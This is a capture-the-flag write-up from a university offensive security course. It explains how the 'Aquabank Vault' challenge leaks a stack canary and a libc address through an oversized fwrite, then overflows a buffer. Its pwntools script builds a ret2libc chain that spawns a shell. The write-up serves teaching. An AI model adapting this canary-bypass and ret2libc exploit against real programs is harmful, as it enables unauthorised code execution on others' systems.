# Aquabank Vault

**Category:** pwn / canary + libc leak via over-read, then ret2libc · **Course:** Offensive Security (PoliTo)

## Challenge

A vault with two options. **Print receipt** reads up to 64 bytes into a 64-byte buffer but then calls `fwrite(buf, 1, 256, stdout)` — writing 256 bytes, far past what was read, so it dumps uninitialised stack. **Open vault** reads 512 bytes into a 128-byte buffer. The binary is built with a stack canary.

## Vulnerability

Two parts combine:

1. **Over-read leak** — the receipt's `fwrite(buf, 1, 256, ...)` prints 256 bytes of stack regardless of how little was read, leaking both the stack canary and a saved libc return address.
2. **Stack overflow** — `open_vault` overflows `combo[128]` via `read(..., 512)`, but a canary guards the return address, so the leaked canary has to be replayed in place.

## Exploitation

1. **Leak:** fill the 64-byte receipt buffer with `A`s, trigger the 256-byte `fwrite`, and read the dump back. From GDB (`buf = rbp-0x50`, `canary = rbp-0x8`): the canary lands at offset **72** and a libc return address at offset **152**. Subtract the known distance (`0x2a1ca`) to get the libc base.
2. **Pwn:** overflow `open_vault` with `A*136`, the leaked canary, 8 bytes for the saved RBP, then a ret2libc chain.

As in `solve.py`:

```python
offset_canary      = 136
canary_leak_offset = 72
offset_leak_libc   = 0x2a1ca

# stage 1 — over-read leak
p.sendafter(b"...(up to 64 chars):\n", b"A" * 64)
leak         = p.recvn(256)
canary       = u64(leak[canary_leak_offset:canary_leak_offset + 8])
libc.address = u64(leak[152:160]) - offset_leak_libc

# stage 2 — ret2libc past the canary
pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
ret     = rop.find_gadget(["ret"])[0]

payload = flat(
    b"A" * offset_canary,
    p64(canary),
    b"B" * 8,                 # saved RBP
    p64(ret),
    p64(pop_rdi),
    p64(next(libc.search(b"/bin/sh\x00"))),
    p64(libc.sym["system"]),
)
```

## Files

- `main.c` — challenge source
- `aquabank-vault` — compiled challenge binary
- `libc.so.6` — target libc (needed so the exploit's offsets match)
- `solve.py` — working exploit (pwntools)

## Flag

`offsec{...redacted...}` — captured against the remote instance; redacted here per standard write-up etiquette.
